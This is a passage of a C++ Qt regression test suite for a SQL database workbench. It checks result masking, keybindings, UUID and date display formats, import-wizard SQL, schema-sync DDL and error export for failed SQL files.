        const QJsonObject maskedObj = quesail::agentResultData(qr, &cfg);
        const QJsonArray maskedRows = maskedObj.value(QStringLiteral("rows")).toArray();
        QCOMPARE(maskedRows.size(), 1);
        const QJsonArray firstRow = maskedRows.at(0).toArray();
        QVERIFY(firstRow.at(1).toString() != QStringLiteral("13812345678"));
        QVERIFY(firstRow.at(2).toString() != QStringLiteral("alice@example.com"));
        QVERIFY(!maskedObj.value(QStringLiteral("maskedColumns")).toArray().isEmpty());

        const QJsonArray tools = quesail::agentToolDefinitions();
        QVERIFY(!tools.isEmpty());
        for (const QJsonValue &val : tools) {
            const QJsonObject tool = val.toObject();
            QVERIFY(tool.value(QStringLiteral("annotations")).isObject());
            QVERIFY(tool.value(QStringLiteral("annotations")).toObject().contains(QStringLiteral("readOnlyHint")));
        }
    }

    // 2. Foreign Key Jump Filter Target (#8644)
    {
        quesail::TableDefinition td;
        td.node.schema = QStringLiteral("public");
        td.node.object = QStringLiteral("orders");
        quesail::TableObject fk;
        fk.kind = quesail::TableObjectKind::ForeignKey;
        fk.name = QStringLiteral("fk_orders_user");
        fk.columns = {QStringLiteral("user_id")};
        fk.referenceSchema = QStringLiteral("public");
        fk.referenceTable = QStringLiteral("users");
        fk.referenceColumns = {QStringLiteral("id")};
        td.objects.push_back(fk);

        const auto jumps = quesail::findOutgoingFkJumps(td, QStringLiteral("user_id"), 42, quesail::DatabaseKind::PostgreSQL);
        QCOMPARE(jumps.size(), 1);
        QCOMPARE(jumps[0].targetSchema, QStringLiteral("public"));
        QCOMPARE(jumps[0].targetTable, QStringLiteral("users"));
        QCOMPARE(jumps[0].targetColumn, QStringLiteral("id"));
        QVERIFY(jumps[0].filterSql.contains(QStringLiteral("42")));
    }

    // 3. Table Designer Column Copy / Paste Deduplication (#9721)
    {
        quesail::TableColumn c1;
        c1.originalName = QStringLiteral("created_at");
        c1.name = QStringLiteral("created_at");
        c1.type = QStringLiteral("DATETIME");
        c1.nullable = false;
        c1.comment = QStringLiteral("创建时间");
        const QByteArray payload = TablePane::serializeTableColumnsForClipboard({c1});
        QVERIFY(!payload.isEmpty());

        const QStringList existing{QStringLiteral("created_at"), QStringLiteral("created_at_copy")};
        const auto pasted = TablePane::deserializeTableColumnsFromClipboard(payload, existing);
        QCOMPARE(pasted.size(), 1);
        QVERIFY(pasted[0].originalName.isEmpty());
        QCOMPARE(pasted[0].name, QStringLiteral("created_at_copy_2"));
        QCOMPARE(pasted[0].type, QStringLiteral("DATETIME"));
        QCOMPARE(pasted[0].comment, QStringLiteral("创建时间"));
    }

    // 4. Nested JSON / Document Tree Viewer in CellInspectorDrawer (#12295)
    {
        quesail::ui::CellInspectorDrawer drawer;
        const QString docJson = QStringLiteral(R"({"user":{"id":7,"roles":["admin","dba"]},"active":true})");
        drawer.inspectRow({QStringLiteral("doc")}, {docJson}, 0, QStringLiteral("json"), {QStringLiteral("文档")});
        QVERIFY(drawer.hasJsonTree());
        QCOMPARE(drawer.jsonTreeTopLevelCount(), 2);

        drawer.inspectRow({QStringLiteral("plain")}, {QStringLiteral("not-json")}, 0);
        QVERIFY(!drawer.hasJsonTree());
    }

    // 5. Emacs Keymap Preset & Readline Cursor Navigation (#3527)
    {
        const auto profile = quesail::builtinKeymapProfile(quesail::KeymapPreset::Emacs);
        QCOMPARE(profile.preset, quesail::KeymapPreset::Emacs);
        QCOMPARE(quesail::keymapPresetKey(profile.preset), QStringLiteral("emacs"));
        QCOMPARE(quesail::keymapPresetFromKey(QStringLiteral("emacs")), quesail::KeymapPreset::Emacs);
        QVERIFY(quesail::findShortcutConflicts(profile).isEmpty());

        SqlEditor editor;
        editor.setPlainText(QStringLiteral("SELECT id FROM orders\nWHERE id = 1"));
        editor.setEmacsKeybindingsEnabled(true);
        QVERIFY(editor.emacsKeybindingsEnabled());

        QTextCursor c = editor.textCursor();
        c.setPosition(3);
        editor.setTextCursor(c);
        QTest::keyClick(&editor, Qt::Key_E, Qt::ControlModifier);
        QCOMPARE(editor.textCursor().positionInBlock(), QStringLiteral("SELECT id FROM orders").size());
        QTest::keyClick(&editor, Qt::Key_A, Qt::ControlModifier);
        QCOMPARE(editor.textCursor().positionInBlock(), 0);
        QTest::keyClick(&editor, Qt::Key_F, Qt::ControlModifier);
        QCOMPARE(editor.textCursor().positionInBlock(), 1);
        QTest::keyClick(&editor, Qt::Key_B, Qt::ControlModifier);
        QCOMPARE(editor.textCursor().positionInBlock(), 0);
        QTest::keyClick(&editor, Qt::Key_N, Qt::ControlModifier);
        QCOMPARE(editor.textCursor().blockNumber(), 1);
        QTest::keyClick(&editor, Qt::Key_P, Qt::ControlModifier);
        QCOMPARE(editor.textCursor().blockNumber(), 0);
        QTest::keyClick(&editor, Qt::Key_D, Qt::ControlModifier);
        QCOMPARE(editor.document()->findBlockByNumber(0).text(), QStringLiteral("ELECT id FROM orders"));
    }
}

void WorkbenchRegressionTest::testSprintIBugRegressions() {
    // Bug #15078: Result grid vertical header allows interactive row-height resizing
    {
        ResultModel model;
        quesail::QueryResult qr;
        qr.columns = {QStringLiteral("body")};
        qr.rows = {{QStringLiteral("line1\nline2\nline3")}};
        model.setResult(qr);

        quesail::ui::ObjectGrid grid;
        grid.setModel(&model);
        quesail::ui::configureResultGrid(&grid);
        QCOMPARE(grid.verticalHeader()->sectionResizeMode(0), QHeaderView::Interactive);
        QCOMPARE(grid.verticalHeader()->minimumSectionSize(), 20);
        grid.setRowHeight(0, 64);
        QCOMPARE(grid.rowHeight(0), 64);
    }

    // Bug #15993: MySQL readTimeout == 0 (unlimited) round-trips without clamping up to 30s
    {
        quesail::ConnectionProfile mysql;
        mysql.driver = quesail::DatabaseKind::MySQL;
        mysql.advanced.readTimeout = 0;
        const QJsonObject json = quesail::connectionOptionsJson(mysql);
        quesail::ConnectionProfile restored;
        restored.driver = quesail::DatabaseKind::MySQL;
        quesail::readConnectionOptions(restored, json);
        QCOMPARE(restored.advanced.readTimeout, 0);
    }

    // Bug #10733: SQL completion inside EXISTS (SELECT ... FROM ...) offers table/column candidates
    {
        auto snap = std::make_shared<quesail::MetadataSnapshot>();
        snap->driver = quesail::DatabaseKind::Db2;
        snap->database = QStringLiteral("SAMPLE");
        snap->schema = QStringLiteral("APP");
        snap->verified = true;
        snap->refreshedMs = QDateTime::currentMSecsSinceEpoch();
        quesail::MetadataObject orders;
        orders.kind = QStringLiteral("table");
        orders.database = QStringLiteral("SAMPLE");
        orders.schema = QStringLiteral("APP");
        orders.name = QStringLiteral("ORDERS");
        orders.columns.push_back({QStringLiteral("ORDER_ID"), QStringLiteral("INTEGER"), {}, 0, true, false, false, true});
        snap->objects.push_back(orders);
        quesail::MetadataCatalog catalog(snap);
        quesail::sql::compiler::NameResolutionContext names{
            "SAMPLE", "APP", quesail::sql::compiler::Dialect::Db2};
        const std::string sql = "SELECT 1 FROM SYSIBM.SYSDUMMY1 WHERE EXISTS (SELECT 1 FROM ORD";
        const auto comp = quesail::sql::compiler::completeSql(
            quesail::sql::compiler::Dialect::Db2, sql, sql.size(), &catalog, names);
        const bool hasOrders = std::any_of(comp.items.cbegin(), comp.items.cend(), [](const auto &item) {
            return QString::fromStdString(item.label).compare(QStringLiteral("ORDERS"), Qt::CaseInsensitive) == 0;
        });
        QVERIFY(hasOrders);
    }

    // Bug #6602: MySQL table design retains secondary index DDL alongside base CREATE TABLE
    {
        quesail::ConnectionProfile mysql;
        mysql.driver = quesail::DatabaseKind::MySQL;
        mysql.version = quesail::DatabaseVersion::MySQL5_7;
        quesail::TableDefinition def;
        def.node.kind = QStringLiteral("table");
        def.node.database = QStringLiteral("shop");
        def.node.name = def.node.object = QStringLiteral("orders");
        quesail::TableColumn c1;
        c1.name = QStringLiteral("id");
        c1.type = QStringLiteral("BIGINT");
        c1.nullable = false;
        c1.primaryKey = 1;
        quesail::TableColumn c2;
        c2.name = QStringLiteral("buyer_id");
        c2.type = QStringLiteral("BIGINT");
        c2.nullable = false;
        def.columns = {c1, c2};
        quesail::TableObject idx;
        idx.kind = quesail::TableObjectKind::Index;
        idx.name = QStringLiteral("idx_buyer_id");
        idx.columns = {QStringLiteral("buyer_id")};
        idx.expression = QStringLiteral("`buyer_id`");
        def.objects = {idx};
        const QString ddl = quesail::createTableSql(mysql, def);
        const QStringList extraIdx = quesail::tableObjectCreates(mysql, {}, def);
        QVERIFY(ddl.contains(QStringLiteral("CREATE TABLE")));
        QVERIFY(ddl.contains(QStringLiteral("idx_buyer_id")) ||
                std::any_of(extraIdx.cbegin(), extraIdx.cend(), [](const QString &s) {
                    return s.contains(QStringLiteral("idx_buyer_id"));
                }));
    }

    // Bug #12307: Modifying table charset on existing MySQL table produces ALTER TABLE (not CREATE TABLE)
    {
        quesail::ConnectionProfile mysql;
        mysql.driver = quesail::DatabaseKind::MySQL;
        quesail::TableDefinition before;
        before.exists = true;
        before.node.kind = QStringLiteral("table");
        before.node.database = QStringLiteral("shop");
        before.node.name = before.node.object = QStringLiteral("items");
        before.charset = QStringLiteral("utf8");
        before.collation = QStringLiteral("utf8_general_ci");
        quesail::TableColumn col;
        col.originalName = col.name = QStringLiteral("id");
        col.type = QStringLiteral("INT");
        col.nullable = false;
        col.primaryKey = 1;
        before.columns = {col};

        quesail::TableDefinition after = before;
        after.charset = QStringLiteral("utf8mb4");
        after.collation = QStringLiteral("utf8mb4_unicode_ci");
        const QStringList alters = quesail::tableChangeSql(mysql, before, after);
        QVERIFY(!alters.isEmpty());
        QVERIFY(std::any_of(alters.cbegin(), alters.cend(), [](const QString &stmt) {
            return stmt.contains(QStringLiteral("ALTER TABLE"), Qt::CaseInsensitive) &&
                   stmt.contains(QStringLiteral("utf8mb4"), Qt::CaseInsensitive);
        }));
        QVERIFY(std::none_of(alters.cbegin(), alters.cend(), [](const QString &stmt) {
            return stmt.trimmed().startsWith(QStringLiteral("CREATE TABLE"), Qt::CaseInsensitive);
        }));
    }

    // Bug #8597: DataPane active cell editor commits edit when switching to another cell
    {
        quesail::ConnectionProfile sqlite;
        sqlite.id = QStringLiteral("s1");
        sqlite.name = QStringLiteral("Local");
        sqlite.driver = quesail::DatabaseKind::SQLite;
        quesail::CatalogNode tbl;
        tbl.kind = QStringLiteral("table");
        tbl.database = QStringLiteral("main");
        tbl.name = tbl.object = QStringLiteral("notes");
        quesail::QueryService service;
        DataPane pane(sqlite, tbl, service, [sqlite] { return sqlite; });
        pane.resize(640, 320);
        pane.show();

        quesail::DataPageResult page;
        quesail::TableColumn colId;
        colId.name = QStringLiteral("id");
        colId.type = QStringLiteral("INTEGER");
        colId.nullable = false;
        colId.primaryKey = 1;
        quesail::TableColumn colBody;
        colBody.name = QStringLiteral("body");
        colBody.type = QStringLiteral("TEXT");
        page.schema.exists = true;
        page.schema.node = tbl;
        page.schema.columns = {colId, colBody};
        page.result.columns = {QStringLiteral("id"), QStringLiteral("body")};
        page.result.rows = {{1, QStringLiteral("first")}, {2, QStringLiteral("second")}};
        page.editable = true;

        pane.acceptPage(page);
        QTest::qWait(20);
        QCOMPARE(pane.grid->verticalHeader()->sectionResizeMode(0), QHeaderView::Interactive);
        const QModelIndex firstIdx = pane.grid->model()->index(0, 1);
        const QModelIndex secondIdx = pane.grid->model()->index(1, 1);
        pane.grid->setCurrentIndex(firstIdx);
        pane.grid->edit(firstIdx);
        auto *activeLineEdit = pane.grid->viewport()->findChild<QLineEdit *>();
        QVERIFY(activeLineEdit != nullptr);
        activeLineEdit->setText(QStringLiteral("edited_first"));
        // Switching cell directly without blurring first must commit, not lose the edit
        pane.grid->setCurrentIndex(secondIdx);
        pane.finishCellEditing();
        QCOMPARE(pane.grid->model()->data(firstIdx, Qt::UserRole).toString(), QStringLiteral("edited_first"));

        // Verify DataPane::applyInitialFilter updates filter request/controls cleanly
        pane.applyInitialFilter(QStringLiteral("body"), quesail::DataFilter::Equal, QStringLiteral("second"));
        QVERIFY(pane.hasActiveFilter());
        QCOMPARE(pane.filterColumn->currentText(), QStringLiteral("body"));
        QCOMPARE(pane.filterValue->text(), QStringLiteral("second"));
    }
}

void WorkbenchRegressionTest::testSprintJUuidInvisibleCharsHoverImportIgnoreAndMultiSql() {
    // 1. UUID display formatting for RAW(16) / BINARY(16) / hex (#16619)
    {
        const QByteArray raw = QByteArray::fromHex("2aa8e2903ab140c7b5889ced0009e8c1");
        const auto formattedBytes = ResultModel::formatUuidValue(raw);
        QVERIFY(formattedBytes.has_value());
        QCOMPARE(*formattedBytes, QStringLiteral("2aa8e290-3ab1-40c7-b588-9ced0009e8c1"));

        const auto formattedHex = ResultModel::formatUuidValue(QStringLiteral("0x2AA8E2903AB140C7B5889CED0009E8C1"));
        QVERIFY(formattedHex.has_value());
        QCOMPARE(*formattedHex, QStringLiteral("2aa8e290-3ab1-40c7-b588-9ced0009e8c1"));
        QVERIFY(!ResultModel::formatUuidValue(QStringLiteral("not-a-uuid")).has_value());

        ResultModel model;
        quesail::QueryResult qr;
        qr.columns = {QStringLiteral("uid")};
        qr.columnTypes = {QStringLiteral("RAW(16)")};
        qr.rows = {{raw}};
        model.setResult(qr);
        model.setColumnFormat(0, ResultModel::ColumnDisplayFormat::Uuid);
        QCOMPARE(model.data(model.index(0, 0), Qt::DisplayRole).toString(),
                 QStringLiteral("2aa8e290-3ab1-40c7-b588-9ced0009e8c1"));
        QCOMPARE(model.data(model.index(0, 0), Qt::UserRole).toByteArray(), raw);

        quesail::ConnectionProfile oracle;
        oracle.driver = quesail::DatabaseKind::Oracle;
        quesail::CatalogNode tbl;
        tbl.kind = QStringLiteral("table");
        tbl.schema = QStringLiteral("HR");
        tbl.name = tbl.object = QStringLiteral("SESSIONS");
        quesail::QueryService service;
        DataPane pane(oracle, tbl, service, [oracle] { return oracle; });
        quesail::DataPageResult page;
        quesail::TableColumn cUid;
        cUid.name = QStringLiteral("uid");
        cUid.type = QStringLiteral("RAW(16)");
        page.schema.exists = true;
        page.schema.node = tbl;
        page.schema.columns = {cUid};
        page.result = qr;
        pane.acceptPage(page);
        pane.model->setColumnFormat(0, ResultModel::ColumnDisplayFormat::Uuid);
        QCOMPARE(pane.model->data(pane.model->index(0, 0), Qt::DisplayRole).toString(),
                 QStringLiteral("2aa8e290-3ab1-40c7-b588-9ced0009e8c1"));
    }

    // 2. Zero-width & invisible character visualization (#16507) + rich hover tooltip (#16672)
    {
        const QString dirty = QStringLiteral("ab") + QChar(0x200B) + QStringLiteral("cd") + QChar(0xFEFF) + QChar(0x00A0);
        const QString marked = ResultModel::visualizeInvisibleChars(dirty);
        QCOMPARE(marked, QStringLiteral("ab[ZWSP]cd[BOM][NBSP]"));

        const QString longBody = QString(1400, QLatin1Char('X')) + QStringLiteral("\nTAIL_LINE");
        const QString tip = ResultModel::formatHoverTooltip(longBody);
        QVERIFY(tip.size() > 1024);
        QVERIFY(tip.contains(QStringLiteral("TAIL_LINE")));

        ResultModel model;
        quesail::QueryResult qr;
        qr.columns = {QStringLiteral("val")};
        qr.rows = {{dirty}, {longBody}};
        model.setResult(qr);
        model.setShowInvisibleChars(true);
        QVERIFY(model.showInvisibleChars());
        QCOMPARE(model.data(model.index(0, 0), Qt::DisplayRole).toString(),
                 QStringLiteral("ab[ZWSP]cd[BOM][NBSP]"));
        QCOMPARE(model.data(model.index(0, 0), Qt::UserRole).toString(), dirty);
        QVERIFY(model.data(model.index(1, 0), Qt::ToolTipRole).toString().contains(QStringLiteral("TAIL_LINE")));
    }

    // 3. Import Wizard duplicate conflict ignore SQL + empty-string preservation (#16680, #11870)
    {
        const QStringList cols{QStringLiteral("id"), QStringLiteral("icon")};
        const QList<QStringList> rows{{QStringLiteral("1"), QStringLiteral("")}};

        const QString mysqlIgnore = ImportWizardDialog::buildInsertPreviewSql(
            quesail::DatabaseKind::MySQL, QStringLiteral("app"), QStringLiteral("items"),
            cols, rows, false, false, 20, true);
        QVERIFY(mysqlIgnore.contains(QStringLiteral("INSERT IGNORE INTO `app`.`items`")));
        QVERIFY(mysqlIgnore.contains(QStringLiteral("VALUES ('1', '');")));

        const QString sqliteIgnore = ImportWizardDialog::buildInsertPreviewSql(
            quesail::DatabaseKind::SQLite, {}, QStringLiteral("items"),
            cols, rows, false, false, 20, true);
        QVERIFY(sqliteIgnore.contains(QStringLiteral("INSERT OR IGNORE INTO \"items\"")));

        const QString pgIgnore = ImportWizardDialog::buildInsertPreviewSql(
            quesail::DatabaseKind::PostgreSQL, QStringLiteral("public"), QStringLiteral("items"),
            cols, rows, false, false, 20, true);
        QVERIFY(pgIgnore.contains(QStringLiteral("ON CONFLICT DO NOTHING;")));
    }

    // 4. SqlEditor objectImportRequested signal (#16610)
    {
        SqlEditor editor;
        QSignalSpy spy(&editor, &SqlEditor::objectImportRequested);
        emit editor.objectImportRequested(QStringLiteral("sales"), QStringLiteral("orders"));
        QCOMPARE(spy.count(), 1);
        QCOMPARE(spy.at(0).at(0).toString(), QStringLiteral("sales"));
        QCOMPARE(spy.at(0).at(1).toString(), QStringLiteral("orders"));
    }
}

void WorkbenchRegressionTest::testSprintJBugRegressions() {
    // Bug #16767: Empty schema name guard + valid identifier quoting in PostgreSQL
    {
        quesail::ConnectionProfile pg;
        pg.driver = quesail::DatabaseKind::PostgreSQL;
        quesail::NamespaceDraft badDraft;
        badDraft.kind = quesail::NamespaceKind::Schema;
        badDraft.name = QStringLiteral("   ");
        QVERIFY_THROWS_EXCEPTION(std::runtime_error, quesail::namespaceSql(pg, badDraft));
        QCOMPARE(quesail::quoteIdentifier(QStringLiteral("app_v2"), quesail::DatabaseKind::PostgreSQL),
                 QStringLiteral("\"app_v2\""));
    }

    // Bug #14252: Column names containing parentheses are quoted cleanly in MySQL/PG
    {
        QCOMPARE(quesail::quoteIdentifier(QStringLiteral("amount(usd)"), quesail::DatabaseKind::MySQL,
                                          quesail::IdentifierQuoting::Minimal),
                 QStringLiteral("`amount(usd)`"));
        QCOMPARE(quesail::quoteIdentifier(QStringLiteral("rate(pct)"), quesail::DatabaseKind::PostgreSQL,
                                          quesail::IdentifierQuoting::Minimal),
                 QStringLiteral("\"rate(pct)\""));
    }

    // Bug #88: Non-existent SQLite file never succeeds as a bogus connection
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        quesail::ConnectionProfile missing;
        missing.driver = quesail::DatabaseKind::SQLite;
        missing.database = dir.filePath(QStringLiteral("does_not_exist_12345.sqlite"));
        QVERIFY_THROWS_EXCEPTION(std::runtime_error, quesail::connectDatabase(missing));
    }

    // Bug #16621: ResultModel exposes searchable raw column names via headerData(Qt::UserRole)
    {
        ResultModel model;
        quesail::QueryResult qr;
        qr.columns = {QStringLiteral("cust_id"), QStringLiteral("order_total")};
        qr.rows = {{1, QStringLiteral("99.50")}};
        model.setResult(qr);
        model.setColumnComments({QStringLiteral("客户编号"), QStringLiteral("订单总额")});
        QCOMPARE(model.headerData(0, Qt::Horizontal, Qt::UserRole).toString(), QStringLiteral("cust_id"));
        QCOMPARE(model.headerData(1, Qt::Horizontal, Qt::UserRole).toString(), QStringLiteral("order_total"));
    }
}

void WorkbenchRegressionTest::testSprintKInListCommentTabsDmyDateAndFailedSqlExport() {
    // 1. Delimited text to SQL IN list conversion (#16831)
    {
        QCOMPARE(quesail::formatDelimitedTextAsInList(QStringLiteral("101, 102\n103\tO'Hare"), true),
                 QStringLiteral("('101', '102', '103', 'O''Hare')"));
        QCOMPARE(quesail::formatDelimitedTextAsInList(QStringLiteral("101，102;-4.5;abc"), false),
                 QStringLiteral("(101, 102, -4.5, 'abc')"));
        QCOMPARE(quesail::formatDelimitedTextAsInList(QStringLiteral(" , , \n\t "), true), QString());

        SqlEditor editor;
        editor.setPlainText(QStringLiteral("WHERE id IN alpha,beta,gamma"));
        QTextCursor cur = editor.textCursor();
        cur.setPosition(12);
        cur.setPosition(28, QTextCursor::KeepAnchor);
        editor.setTextCursor(cur);
        QVERIFY(editor.convertSelectionToInList(true));
        QCOMPARE(editor.toPlainText(), QStringLiteral("WHERE id IN ('alpha', 'beta', 'gamma')"));
    }

    // 2. Leading SQL comment tab naming & preservation on rerun/refresh (#16715, #16824)
    {
        QCOMPARE(quesail::extractLeadingSqlCommentTitle(QStringLiteral("-- 工单头表\nSELECT * FROM wo")),
                 QStringLiteral("工单头表"));
        QCOMPARE(quesail::extractLeadingSqlCommentTitle(QStringLiteral("#测试\nSELECT 1;")),
                 QStringLiteral("测试"));
        QCOMPARE(quesail::extractLeadingSqlCommentTitle(QStringLiteral("-- ========\n/* 今日订单 */\nSELECT 1")),
                 QStringLiteral("今日订单"));
        QVERIFY(quesail::extractLeadingSqlCommentTitle(QStringLiteral("SELECT 1")).isEmpty());

        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString dbPath = dir.filePath(QStringLiteral("comment_tabs.sqlite"));
        {
            QFile f(dbPath);
            QVERIFY(f.open(QIODevice::WriteOnly));
        }
        quesail::ConnectionProfile sqlite;
        sqlite.id = QStringLiteral("sprint-k-tabs");
        sqlite.driver = quesail::DatabaseKind::SQLite;
        sqlite.database = dbPath;

        quesail::QueryService service;
        QSignalSpy querySpy(&service, &quesail::QueryService::completed);
        QVERIFY(service.run(
            sqlite,
            QStringLiteral("-- 工单头表\nSELECT 1 AS a;\n/* 测试 */\nSELECT 2 AS b;"),
            quesail::QueryLimits{},
            quesail::QueryExecutionOptions{}));
        QVERIFY(querySpy.wait(5000));
        const auto outcome = querySpy.takeFirst().at(0).value<quesail::QueryOutcome>();
        QVERIFY2(outcome.result.error.isEmpty(), qPrintable(outcome.result.error));
        QCOMPARE(outcome.results.size(), 2);
        QCOMPARE(outcome.results.at(0).title, QStringLiteral("工单头表"));
        QCOMPARE(outcome.results.at(1).title, QStringLiteral("测试"));

        QueryPane pane({sqlite}, quesail::WorkspaceTabKind::Query);
        pane.showResults(outcome);
        QCOMPARE(pane.resultTabs->tabText(pane.resultTabs->indexOf(pane.table)), QStringLiteral("工单头表"));
        QVERIFY(pane.resultTabs->count() >= 3);
        bool foundSecond = false;
        for (int i = 0; i < pane.resultTabs->count(); ++i) {
            if (pane.resultTabs->tabText(i) == QStringLiteral("测试"))
                foundSecond = true;
        }
        QVERIFY(foundSecond);

        // Simulate a manual rename and ensure subsequent refresh preserves custom title
        pane.customPrimaryResultTitle_ = QStringLiteral("核心工单");
        pane.showResults(outcome);
        QCOMPARE(pane.resultTabs->tabText(pane.resultTabs->indexOf(pane.table)), QStringLiteral("核心工单"));
        pane.discardCachedResults();
        QVERIFY(pane.customPrimaryResultTitle_.isEmpty());
    }

    // 3. DD/MM/YYYY date and datetime display formats (#16778)
    {
        const QDate sampleDate(2026, 12, 13);
        const QDateTime sampleDt(sampleDate, QTime(15, 4, 5));
        QCOMPARE(ResultModel::formatDateDmyValue(sampleDate, ResultModel::ColumnDisplayFormat::DateDmy),
                 std::optional<QString>(QStringLiteral("13/12/2026")));
        QCOMPARE(ResultModel::formatDateDmyValue(sampleDt, ResultModel::ColumnDisplayFormat::DateTimeDmy),
                 std::optional<QString>(QStringLiteral("13/12/2026 15:04:05")));
        QCOMPARE(ResultModel::formatDateDmyValue(QStringLiteral("2026-01-09T08:30:00Z"),
                                                 ResultModel::ColumnDisplayFormat::DateTimeDmy),
                 std::optional<QString>(QStringLiteral("09/01/2026 08:30:00")));
        QCOMPARE(ResultModel::formatDateDmyValue(QStringLiteral("not-a-date"),
                                                 ResultModel::ColumnDisplayFormat::DateDmy),
                 std::nullopt);

        ResultModel model;
        quesail::QueryResult qr;
        qr.columns = {QStringLiteral("created_at")};
        qr.rows = {{QStringLiteral("2026-12-13 15:04:05")}};
        model.setResult(qr);
        model.setColumnFormat(0, ResultModel::ColumnDisplayFormat::DateDmy);
        QCOMPARE(model.data(model.index(0, 0), Qt::DisplayRole).toString(), QStringLiteral("13/12/2026"));
        QVERIFY(model.data(model.index(0, 0), Qt::ToolTipRole).toString().contains(QStringLiteral("原始值:")));
        model.setColumnFormat(0, ResultModel::ColumnDisplayFormat::DateTimeDmy);
        QCOMPARE(model.data(model.index(0, 0), Qt::DisplayRole).toString(), QStringLiteral("13/12/2026 15:04:05"));
    }

    // 4. Failed SQL export with error comments and execution timestamps (#16631, #12292)
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString dbPath = dir.filePath(QStringLiteral("sql_task_fail.sqlite"));
        {
            QFile f(dbPath);
            QVERIFY(f.open(QIODevice::WriteOnly));
        }
        const QString sqlPath = dir.filePath(QStringLiteral("mixed.sql"));
        {
            QFile f(sqlPath);
            QVERIFY(f.open(QIODevice::WriteOnly));
            f.write("CREATE TABLE t_ok (id INTEGER PRIMARY KEY);\n"
                    "INSERT INTO missing_table VALUES (1);\n"
                    "INSERT INTO t_ok VALUES (7);\n");
        }

        quesail::ConnectionProfile sqlite;
        sqlite.id = QStringLiteral("sprint-k-sqltask");
        sqlite.driver = quesail::DatabaseKind::SQLite;
        sqlite.database = dbPath;

        quesail::SqlFileTask taskReq;
        taskReq.files = {sqlPath};
        taskReq.continueOnError = true;
        const auto res = quesail::executeSqlFileTask(sqlite, taskReq, {quesail::cancellation(), {}});
        QVERIFY(res.detail.contains(QStringLiteral("执行 3 条，成功 2 条，错误 1 项")));
        QVERIFY(res.detail.contains(QStringLiteral("开始时间：")));
        QVERIFY(res.detail.contains(QStringLiteral("结束时间：")));
        QVERIFY(res.failedSqlExport.contains(QStringLiteral("-- 文件: mixed.sql (第 2 行)")));
        QVERIFY(res.failedSqlExport.contains(QStringLiteral("-- 错误:")));
        QVERIFY(res.failedSqlExport.contains(QStringLiteral("INSERT INTO missing_table VALUES (1);")));
    }
}

void WorkbenchRegressionTest::testSprintKBugRegressions() {
    // Bug #16758: ResultModel sort never duplicates same column & readDataPage rejects duplicate ORDER BY
    {
        ResultModel model;
        quesail::QueryResult qr;
        qr.columns = {QStringLiteral("id"), QStringLiteral("name")};
        qr.rows = {{2, QStringLiteral("b")}, {1, QStringLiteral("a")}};
        model.setResult(qr);
        model.setSortColumn(0, Qt::AscendingOrder, true);
        model.setSortColumn(0, Qt::DescendingOrder, true);
        QCOMPARE(model.sortColumns().size(), 1);
        QCOMPARE(model.sortColumns().first().order, Qt::DescendingOrder);

        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        const QString dbPath = dir.filePath(QStringLiteral("sort_dup.sqlite"));
        {
            QFile f(dbPath);
            QVERIFY(f.open(QIODevice::WriteOnly));
        }
        quesail::ConnectionProfile sqlite;
        sqlite.id = QStringLiteral("sprint-k-sort");
        sqlite.driver = quesail::DatabaseKind::SQLite;
        sqlite.database = dbPath;
        {
            auto db = quesail::connectDatabase(sqlite);
            const auto created = db->executeDefinition(QStringLiteral("CREATE TABLE items (id INTEGER PRIMARY KEY)"),
                                                       {}, quesail::cancellation());
            QVERIFY(created.error.isEmpty());
        }
        quesail::DataPageRequest req;
        req.node.kind = QStringLiteral("table");
        req.node.object = req.node.name = QStringLiteral("items");
        req.order = {{QStringLiteral("id"), false}, {QStringLiteral("id"), true}};
        const auto page = quesail::readDataPage(sqlite, req, quesail::cancellation());
        QVERIFY(page.error.contains(QStringLiteral("同一字段只能参加一次排序")));
    }

    // Bug #16581: Schema compare sync SQL preserves balanced DEFAULT '' without dropping closing quote
    {
        quesail::TableDefinition src;
        src.node.kind = QStringLiteral("table");
        src.node.schema = QStringLiteral("app");
        src.node.name = src.node.object = QStringLiteral("erp_auto_outbound");
        src.exists = true;
        src.detailsLoaded = true;
        quesail::TableColumn c;
        c.name = c.originalName = QStringLiteral("product_name");
        c.type = QStringLiteral("varchar(255)");
        c.nullable = false;
        c.defaultExpression = QStringLiteral("''");
        c.comment = QStringLiteral("产品名称");
        src.columns = {c};

        quesail::er::Project sp, tp;
        sp.driver = quesail::DatabaseKind::MySQL;
        tp.driver = quesail::DatabaseKind::MySQL;
        sp.add(src);
        quesail::TableDefinition dst = src;
        dst.columns[0].type = QStringLiteral("varchar(128)");
        dst.columns[0].nullable = true;
        dst.columns[0].defaultExpression.clear();
        tp.add(dst);
        const auto cmp = quesail::compareSchemaProjects(sp, tp);
        quesail::ConnectionProfile mysql;
        mysql.driver = quesail::DatabaseKind::MySQL;
        const QStringList ddl = quesail::generateSchemaSyncSql(mysql, cmp, {QStringLiteral("erp_auto_outbound")});
        const QString joined = ddl.join(QLatin1Char('\n'));
        QVERIFY(joined.contains(QStringLiteral("DEFAULT ''")));
        QVERIFY(!joined.contains(QStringLiteral("DEFAULT ' COMMENT")));
    }

    // Bug #16527: Numeric filter (> 1) strictly excludes negative numbers and values <= 1
    {
        quesail::QueryResult qr;
        qr.columns = {QStringLiteral("score")};
        qr.columnTypes = {QStringLiteral("BIGINT")};
        qr.rows = {{-100}, {-1}, {0}, {1}, {2}, {100}};
        const QVector<int> matched = quesail::filterCachedResult(
            qr, quesail::DatabaseKind::SQLite, QStringLiteral("score > 1"), quesail::cancellation());
        QCOMPARE(matched, QVector<int>({4, 5}));
    }
}

void WorkbenchRegressionTest::testSprintLSourceSaveAlterCopyTabPrefixPlanColorAndF12() {
    // 1. SourcePane "保存到本地" SQL export & package body naming (#16586)
    {
        QTemporaryDir dir;
        QVERIFY(dir.isValid());
        quesail::ConnectionProfile oracle;
        oracle.driver = quesail::DatabaseKind::Oracle;
        quesail::CatalogNode pkgBody;
        pkgBody.kind = QStringLiteral("packageBody");
        pkgBody.schema = QStringLiteral("HR");
        pkgBody.name = pkgBody.object = QStringLiteral("PKG_UTIL");
        QCOMPARE(SourcePane::suggestedLocalSqlFilename(pkgBody), QStringLiteral("HR_PKG_UTIL_body.sql"));

        SourcePane srcPane(oracle, pkgBody, false);
        const QString bodySql = QStringLiteral("CREATE OR REPLACE PACKAGE BODY hr.pkg_util AS\nBEGIN\n  NULL;\nEND;\n");
        srcPane.editor->setPlainText(bodySql);
